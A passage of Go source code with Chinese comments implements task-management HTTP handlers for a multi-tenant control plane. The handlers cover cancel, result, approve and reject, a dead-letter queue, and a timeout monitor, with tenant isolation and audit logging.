			TenantID: tenant, UserID: actx.UserID, Action: "cancel_task", Target: id, Level: events.LevelInfo,
		})
	}
	// SSE：通知前端任务已取消（任务表对应行状态翻 cancelled）
	// 租户隔离：携带 tenant，仅同租户订阅者收到。
	// 携带 ctx 的 trace_id，使 SSE 事件与链路追踪关联。
	s.publishEvent(r.Context(), "task_status", tenant, map[string]string{
		"taskID": id,
		"status": "cancelled",
	})
	// 取消传播：将取消信号下发给执行该任务的 agent（SSE event type "task_cancel"）。
	// agent 侧收到后中止本地执行（不回写 store，避免误触重试/死信）。
	task := s.store.TaskByID(r.Context(), id)
	if task != nil && task.AgentID != "" {
		s.publishTaskCancel(r.Context(), task.AgentID, id, task.TenantID)
	}
	paginate.WriteJSON(w, http.StatusOK, map[string]string{"status": "cancelled", "taskID": id})
}

// handleTaskResult 处理 GET /api/v1/tasks/{id}/result：返回单条执行结果（A5/F7）。
// 租户隔离：requireAuth 时仅返回本租户任务的结果（通过任务的租户归属判定）。
func (s *Server) handleTaskResult(w http.ResponseWriter, r *http.Request, id string) {
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:read"); !ok {
		return
	}
	res := s.store.TaskResult(r.Context(), id)
	if res == nil {
		paginate.WriteJSON(w, http.StatusNotFound, map[string]string{"error": "result not found"})
		return
	}
	// 租户隔离：结果对应的任务须属于当前租户（requireAuth 时强制）。
	// 经 TaskByID 索引 O(1) 直查任务并校验租户归属，避免遍历 AllTasks（原 O(N)）。
	if actx.TenantID != "" {
		t := s.store.TaskByID(r.Context(), id)
		if t == nil || t.TenantID != actx.TenantID {
			paginate.WriteJSON(w, http.StatusForbidden, map[string]string{"error": "tenant mismatch"})
			return
		}
	}
	paginate.WriteJSON(w, http.StatusOK, domain.TaskResultFromProto(res))
}

// ============================================================================
// 修复 10：作业审批 API
// ============================================================================

// handleApproveTask 处理 POST /api/v1/tasks/{id}/approve：审批通过任务。
// 将 pending_approval 状态的任务翻为 pending，使其可被 agent 领取执行。
func (s *Server) handleApproveTask(w http.ResponseWriter, r *http.Request, id string) {
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:approve"); !ok {
		return
	}
	if !s.store.ApproveTask(r.Context(), id, actx.TenantID, actx.UserID) {
		paginate.WriteJSON(w, http.StatusNotFound, map[string]string{"error": "task not found, not pending_approval, or tenant mismatch"})
		return
	}
	// 携带 ctx 的 trace_id，使审计日志与链路追踪关联。
	s.audit(r.Context(), &proto.AuditEvent{
		TenantID: actx.TenantID, UserID: actx.UserID, Action: "approve_task", Target: id,
		Detail: "approved via HTTP",
	})
	if s.bus != nil {
		s.bus.Publish(r.Context(), events.Event{
			TenantID: actx.TenantID, UserID: actx.UserID, Action: "approve_task", Target: id, Level: events.LevelInfo,
		})
	}
	// SSE：通知前端任务已审批通过。
	// 携带 ctx 的 trace_id，使 SSE 事件与链路追踪关联。
	s.publishEvent(r.Context(), "task_status", actx.TenantID, map[string]string{
		"taskID": id,
		"status": "pending",
	})
	paginate.WriteJSON(w, http.StatusOK, map[string]string{"status": "approved", "taskID": id})
}

// handleRejectTask 处理 POST /api/v1/tasks/{id}/reject：审批拒绝任务。
// 将 pending_approval 状态的任务翻为 rejected（终态，不可执行）。
// 请求体（可选）：{"reason": "..."}
func (s *Server) handleRejectTask(w http.ResponseWriter, r *http.Request, id string) {
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:approve"); !ok {
		return
	}
	var body struct {
		Reason string `json:"reason"`
	}
	if err := decodeJSONBody(w, r, &body); err != nil && err != io.EOF {
		logx.Error(r.Context(), "controlplane: handleRejectTask 解析请求体失败", err)
	}
	if !s.store.RejectTask(r.Context(), id, actx.TenantID, actx.UserID) {
		paginate.WriteJSON(w, http.StatusNotFound, map[string]string{"error": "task not found, not pending_approval, or tenant mismatch"})
		return
	}
	// 携带 ctx 的 trace_id，使审计日志与链路追踪关联。
	s.audit(r.Context(), &proto.AuditEvent{
		TenantID: actx.TenantID, UserID: actx.UserID, Action: "reject_task", Target: id,
		Detail: sanitizeAuditDetail("rejected via HTTP: " + body.Reason),
	})
	if s.bus != nil {
		s.bus.Publish(r.Context(), events.Event{
			TenantID: actx.TenantID, UserID: actx.UserID, Action: "reject_task", Target: id, Level: events.LevelInfo,
		})
	}
	// SSE：通知前端任务已审批拒绝。
	// 携带 ctx 的 trace_id，使 SSE 事件与链路追踪关联。
	s.publishEvent(r.Context(), "task_status", actx.TenantID, map[string]string{
		"taskID": id,
		"status": "rejected",
	})
	paginate.WriteJSON(w, http.StatusOK, map[string]string{"status": "rejected", "taskID": id})
}

// ============================================================================
// Wave 4-D：死信队列（DLQ）API
// ============================================================================

// handleListDeadLetterTasks 处理 GET /api/v1/tasks/dead-letter：列出死信任务。
// 死信任务：DeadLetter=true 且 status=failed。租户隔离 + 分页。
func (s *Server) handleListDeadLetterTasks(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet {
		paginate.JSONError(w, http.StatusMethodNotAllowed, "method not allowed")
		return
	}
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:read"); !ok {
		return
	}
	tasks := s.store.AllTasks(r.Context(), actx.TenantID)
	out := make([]*domain.Task, 0, len(tasks))
	for _, t := range tasks {
		if !t.DeadLetter || t.Status != "failed" {
			continue
		}
		out = append(out, domain.TaskFromProto(t))
	}
	if s.metrics != nil {
		s.metrics.SetDeadLetterSize(len(out)) // 死信堆积快照（store 内部翻转，仅 DLQ 请求时采样）
	}
	page, pageSize := paginate.ParsePagination(r.URL.Query())
	if page == 0 {
		paginate.WriteJSON(w, http.StatusOK, out)
		return
	}
	total := len(out)
	start := (page - 1) * pageSize
	if start >= total {
		start = total
	}
	end := start + pageSize
	if end > total {
		end = total
	}
	paginate.WriteJSON(w, http.StatusOK, paginate.PaginateResult{
		Data: out[start:end], Total: total, Page: page, PageSize: pageSize, HasMore: end < total,
	})
}

// handleRetryDeadLetterTask 处理 POST /api/v1/tasks/{id}/retry：重新入队死信任务。
// 重置 DeadLetter=false, status=pending, retry_count=0，清除 ClaimedBy/ClaimedAt。
func (s *Server) handleRetryDeadLetterTask(w http.ResponseWriter, r *http.Request, id string) {
	if r.Method != http.MethodPost {
		paginate.JSONError(w, http.StatusMethodNotAllowed, "method not allowed")
		return
	}
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:write"); !ok {
		return
	}
	if !s.store.RetryDeadLetterTask(r.Context(), id, actx.TenantID) {
		paginate.WriteJSON(w, http.StatusNotFound, map[string]string{"error": "dead letter task not found or not retryable (not DeadLetter/failed / tenant mismatch)"})
		return
	}
	// 携带 ctx 的 trace_id，使审计日志与链路追踪关联。
	s.audit(r.Context(), &proto.AuditEvent{
		TenantID: actx.TenantID, UserID: actx.UserID, Action: "retry_dead_letter", Target: id,
		Detail: "dead letter retried via HTTP",
	})
	if s.bus != nil {
		s.bus.Publish(r.Context(), events.Event{
			TenantID: actx.TenantID, UserID: actx.UserID, Action: "retry_dead_letter", Target: id, Level: events.LevelInfo,
		})
	}
	// SSE：通知前端任务已重新入队（status 翻 pending）。
	s.publishEvent(r.Context(), "task_status", actx.TenantID, map[string]string{
		"taskID": id,
		"status": "pending",
	})
	paginate.WriteJSON(w, http.StatusOK, map[string]string{"status": "retry", "taskID": id})
}

// handlePurgeDeadLetterTask 处理 DELETE /api/v1/tasks/{id}/dead-letter：移除死信任务。
func (s *Server) handlePurgeDeadLetterTask(w http.ResponseWriter, r *http.Request, id string) {
	if r.Method != http.MethodDelete {
		paginate.JSONError(w, http.StatusMethodNotAllowed, "method not allowed")
		return
	}
	actx, ok := s.requireTenantContext(w, r)
	if !ok {
		return
	}
	if _, ok := s.requireProd(w, r, "task:write"); !ok {
		return
	}
	if !s.store.DeleteTask(r.Context(), id, actx.TenantID) {
		paginate.WriteJSON(w, http.StatusNotFound, map[string]string{"error": "dead letter task not found or tenant mismatch"})
		return
	}
	// 携带 ctx 的 trace_id，使审计日志与链路追踪关联。
	s.audit(r.Context(), &proto.AuditEvent{
		TenantID: actx.TenantID, UserID: actx.UserID, Action: "purge_dead_letter", Target: id,
		Detail: "dead letter purged via HTTP",
	})
	if s.bus != nil {
		s.bus.Publish(r.Context(), events.Event{
			TenantID: actx.TenantID, UserID: actx.UserID, Action: "purge_dead_letter", Target: id, Level: events.LevelInfo,
		})
	}
	paginate.WriteJSON(w, http.StatusOK, map[string]string{"status": "purged", "taskID": id})
}

// publishTaskCancel 将取消信号发布为 SSE event "task_cancel" 到目标 agent 的事件通道。
// 租户隔离：携带 tenantID，仅同租户订阅者收到。事件不持久化，仅作实时下发。
func (s *Server) publishTaskCancel(ctx context.Context, agentID, taskID, tenantID string) {
	s.publishEvent(ctx, "task_cancel", tenantID, map[string]string{
		"taskID":  taskID,
		"agentID": agentID,
	})
}

// ============================================================================
// Wave 4-D：任务超时监控
// ============================================================================

// monitorTaskTimeouts 周期扫描 running 任务，若 now - createdAt > Timeout 秒则取消。
// 每 30s 检查一次，仅 leader 执行（避免多副本重复取消）。ctx 取消即退出。
func (s *Server) monitorTaskTimeouts(ctx context.Context) {
	ticker := time.NewTicker(30 * time.Second)
	defer ticker.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-ticker.C:
			leader := s.store.IsLeader(ctx)
			s.recordLeaderGate("timeout", leader)
			if !leader {
				continue
			}
			now := time.Now()
			for _, t := range s.store.AllTasks(ctx, "") {
				if t.Status != "running" || t.Timeout <= 0 {
					continue
				}
				// 超时基准：优先 ClaimedAt（领取时刻），未领取（零值）才退回 CreatedAt。
				// 旧实现恒用 CreatedAt：任务排队 5 分钟而 Timeout=60s 时，now-CreatedAt
				// 早已越过阈值，任务一开跑就被 monitorTaskTimeouts 取消（领取即杀）。
				deadline := t.CreatedAt
				if !t.ClaimedAt.IsZero() {
					deadline = t.ClaimedAt
				}
				if now.Sub(deadline) > time.Duration(t.Timeout)*time.Second {
					s.store.CancelTask(ctx, t.TaskID, t.TenantID)
					// 向 agent 下发取消信号。
					if t.AgentID != "" {
						s.publishTaskCancel(ctx, t.AgentID, t.TaskID, t.TenantID)
					}
					logx.Info(ctx, "任务超时已取消", "taskID", t.TaskID, "agentID", t.AgentID, "timeout", t.Timeout)
				}
			}
		}
	}
}
